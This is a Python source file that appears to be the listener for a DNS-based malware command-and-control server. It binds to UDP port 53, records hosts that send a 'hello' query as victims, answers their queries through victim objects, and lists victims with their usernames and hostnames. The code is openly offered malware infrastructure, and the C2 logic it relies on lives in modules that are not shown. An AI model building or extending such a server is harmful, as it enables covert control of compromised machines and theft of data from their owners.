from objects.Victim import Victim
from objects.DNSQuery import DNSQuery
from socket import socket
from socket import AF_INET, SOCK_DGRAM
import logging


class QueriesManager:

    victims: dict[str, Victim]
    s: socket
    max_paquet_size: int = 65527

    def __init__(self) -> None:
        self.victims = {}

    def start(
        self, listening_host: str = "localhost", listening_port: int = 53
    ) -> None:
        logging.basicConfig(level=logging.INFO)
        logging.info(
            f"Sarting malware server on {listening_host} {listening_port} (UDP)."
        )
        self.s = socket(AF_INET, SOCK_DGRAM)
        self.s.bind((listening_host, listening_port))
        while True:
            data, (host, port) = self.s.recvfrom(QueriesManager.max_paquet_size)
            dnsquery = DNSQuery(data)
            if dnsquery.isHelloQuery():
                self.victims[host] = Victim(host, port)
            response = self.victims[host].getResponse(dnsquery)
            self.s.sendto(response, (host, port))

    def close(self) -> None:
        self.s.close()

    def listVictims(self) -> str:
        return "/n".join(
            map(
                lambda vic: f"IP: {vic.ip_adress}, Port: {vic.port}, Username: {vic.username}, Hostname: {vic.hostname}",
                self.victims.values(),
            )
        )
